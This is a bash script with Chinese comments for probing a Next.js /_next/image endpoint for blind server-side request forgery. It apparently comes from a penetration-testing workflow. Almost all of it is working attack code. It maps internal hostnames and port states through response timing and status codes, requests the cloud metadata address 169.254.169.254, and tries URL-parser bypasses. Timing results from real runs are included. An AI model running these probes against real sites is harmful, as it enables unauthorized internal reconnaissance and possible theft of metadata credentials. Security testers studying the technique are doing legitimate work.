#!/usr/bin/env bash
# =============================================================================
# Next.js /_next/image「只按 scheme 过滤」：https 侧无 host 白名单
#   → 盲 server-side request validation（内网主机存在性 + 端口状态耗时 oracle）
# =============================================================================
# 与其它形态区分（判据搞混会直接得出相反结论）：
#   KB 857          remotePatterns 未收紧 → 任意外部 https 图片能 200 回吐真实字节
#   KB 1032/28483   remotePatterns 空集   → 绝对 URL 一律 400/30，判死
#   KB nextjs-image-500-21-not-a-reachability-oracle（负面）
#                   指出「单发 500/21 不承载可达性」——正确，但结论不是「判死」，
#                   而是「必须先把耗时标定成档位、多轮重复后再用档位判」
#   本条（第三种形态）：400/30 只代表「http 协议被拒」，https 侧根本不查 host
#
# 前置
#   1) 目标 Next.js 站点，/_next/image 匿名可达（无需 Cookie / token）
#   2) 一个已知能被该 optimizer 取回的公网 https 图片（阳性对照，必须有）
#   3) 直连出口：curl --noproxy '*'，或走不经录制/改写型代理的裸 TCP / SOCKS 通道
#
# 六档判据（先在该目标上标定一次；档位语义比状态码本身重要）
#   400 / 30B  "url" parameter is not allowed                            → 协议档：http 被拒（未发起取数）
#   400 / 43B  The requested resource isn't a valid image                 → 本地相对路径非图
#   400 / 65B  Unable to optimize image and unable to fallback ...         → 协议相对 // 绕过 host 检查但取数失败
#   403 / 57B  "url" parameter is valid but upstream response is invalid   → 校验通过 + 到达上游（上游状态透传）
#   500 / 21B  Internal Server Error                                       → 校验通过、取数失败（DNS/连接/超时，统一体）
#   200 + image/*                                                          → 取数成功（阳性对照）
#
# ★ 核心判别一：唯一变量法 —— 同一 host 只改 scheme
#     http://<anything>/...    → 400/30
#     https://<same thing>/... → 非 30B（500/21 / 403/57 / 200）
#   协议大小写不敏感（HTTP:// / hTtP:// 仍 400/30）⇒ 30B 是 scheme 规范化后的拒绝，
#   不是 hostname 拒绝。跳过这一步就会误判成「remotePatterns 空集」而收手。
#
# ★ 核心判别二：耗时四档标定（500/21 本身不承载可达性，耗时档才承载）
#    A 快档  1.0~2.5s    NXDOMAIN / DNS 失败 / 端口 RST 主动拒绝
#    B 中档  2.5~8s      DNS 通、TCP 连上，但 TLS/HTTP 阶段失败（公网真实主机的常见落点）
#    C 慢档  10~35s      静默丢包：SYN 无响应（RFC1918 黑洞、TEST-NET、169.254.169.254、
#                        解析到内网但无人监听的存活主机名）
#    D 成功  200 + image/* + 真图片魔数
#    判据只在 A vs C 之间成立（差 6~15 倍）。
#  ⚠ 单发不可判定：同一主机跨轮次会翻档。实测某内网名在 03:0x 轮落 2.6~3.6s（A 档），
#    在 12:49 轮落 19.29s（C 档）；同一地址 12.26s 复测 32.90s。
#    因此：① 每档至少 2 发、间隔数分钟；② 优先用「同一轮内的相对排序」；
#          ③ 只有稳定分离（多次重复一致）才写 oracle 结论，否则记为空白。
# =============================================================================
set -u
T="${T:-https://<target>}"
IMG_HOST="${IMG_HOST:-<public-image-host>}"                # 已知能被该 optimizer 取回的公网图片域
IMG_PATH="${IMG_PATH:-/favicon.ico}"
INT_HOST="${INT_HOST:-<internal-svc>.<internal-zone>}"     # 从首页内联 __SERVER_ENV / JS chunk 捞到的内网主机名
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

enc(){ python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$1"; }

probe(){ # $1=label  $2=raw url（未编码）
  local lbl="$1" u="$2"
  printf '%-20s ' "$lbl"
  curl -sk --noproxy '*' -m 60 -A "$UA" \
    -o "/tmp/noi_$lbl.bin" -D "/tmp/noi_$lbl.hdr" \
    -w 'HTTP=%{http_code} size=%{size_download} t=%{time_total}\n' \
    "$T/_next/image?url=$(enc "$u")&w=64&q=75&cb=$(date +%s%N)"
  head -c 70 "/tmp/noi_$lbl.bin" | tr -d '\0' | tr '\n' ' '; echo; echo '   ---'
  sleep 2.2
}

echo "== [0] 阳性对照：证明 optimizer 真能出网取数 =="
probe pos_ref "https://$IMG_HOST$IMG_PATH"
# 期望 200 + image/*，首 4 字节为真图片魔数（ICO 00 00 01 00 / PNG 89 50 4E 47 / JPEG FF D8 FF E0）

echo "== [1] 唯一变量法：同一 host 只换 scheme =="
probe sch_http  "http://127.0.0.1/api/health"
probe sch_https "https://127.0.0.1/api/health"
probe lo_http   "http://localhost/api/health"
probe lo_https  "https://localhost/api/health"
probe sv_http   "http://$INT_HOST/api/health"
probe sv_https  "https://$INT_HOST/api/health"
# 判据：http 档全 400/30B；https 档全部不再是 30B ⇒ host 白名单不存在

echo "== [2] 协议大小写（确认 30B 来自 scheme 规范化而非 host） =="
probe up_http   "HTTP://$INT_HOST/api/health"
probe mix_http  "hTtP://$INT_HOST/api/health"

echo "== [3] https 侧 host 接受面（全部不该出现 30B） =="
probe ext_google  "https://www.google.com/favicon.ico"
probe ext_httpbin "https://httpbin.org/image/png"
probe ext_bing    "https://www.bing.com/favicon.ico"
probe ext_example "https://example.com/"

echo "== [4] 耗时分层：内网主机存在性（A 快档 vs C 慢档，至少两轮） =="
for h in "$INT_HOST" "${INT_HOST%%.*}-b2.${INT_HOST#*.}" "${INT_HOST%%.*}-b3.${INT_HOST#*.}" \
         "${INT_HOST%%.*}-b9.${INT_HOST#*.}" "zz$RANDOM.invalid"; do
  probe "t_$(echo "$h" | tr -c 'a-zA-Z0-9' '_')" "https://$h/api/health"
done
# 标定实测（12:49 轮）：
#   存活内网名 b1 12.26s（另轮复测 32.90s）、b2 14.10s、b3 19.29s      → C 慢档
#   构造的不存在内网名 2.07s、NXDOMAIN 1.68s                          → A 快档
#   10.255.255.1 12.60s、192.0.2.1 13.35s、169.254.169.254 12.41s     → C 慢档
#   example.com 4.50s / httpbin 2.90s / google 5.36s / bing 13.84s     → B~C 混叠，不能单发下结论
# ⚠ b3 在另一轮（03:0x）曾落 2.59~3.56s 的 A 档 ⇒ 必须多轮重复，见上方「单发不可判定」

echo "== [5] 端口维：主动拒绝 vs 被过滤 =="
for p in 443 1 80 8080; do
  probe "p_$p" "https://$IMG_HOST:$p/x.png"
done
# 标定实测：被放行主机 :443 有效路径 → 200/1150B image/x-icon；
#           同主机 :1（关闭端口）→ 500/21 t=1.17s 快档（RST）
#           内网名 :80 → 0.83~1.28s 快档；:443/:8080 → 11~22s 慢档
# ⇒ 连接的是我方指定端口，端口不在任何校验范围

echo "== [6] 上游状态码透传（证明取数确达上游，而非本地伪造） =="
probe up_404 "https://$IMG_HOST/qa-nope-$RANDOM.png"
# 标定实测：不存在路径 → 403/57B「"url" parameter is valid but upstream response is invalid」（2/2）
#           上游真 403 被逐字透传，说明请求确实打到了上游

echo "== [7] 解析层绕过（本形态下基本全失败，仅用于确认边界） =="
probe by_userinfo "https://$IMG_HOST:443@169.254.169.254/"
probe by_traildot "https://$IMG_HOST./"
probe by_protorel "//169.254.169.254/latest/meta-data/"

echo
echo "== 结论口径 =="
echo "  成立条件：① 阳性对照 200+真图片；② http 档 400/30 而 https 档非 30B；③ A 快档(~2s) 与 C 慢档(≥10s) 多轮重复可稳定分离"
echo "  能力边界：零内容回吐 ⇒ 盲 server-side request validation / 内网存活与端口态 oracle，不是任意文件读；"
echo "           若任一发返回了内部正文（metadata 文本、内部 JSON）⇒ 立即改判 critical 并重新取证"
echo "  定级：仅拿到状态码/耗时 ⇒ medium；拿到任一内部字节或可读元数据 ⇒ critical"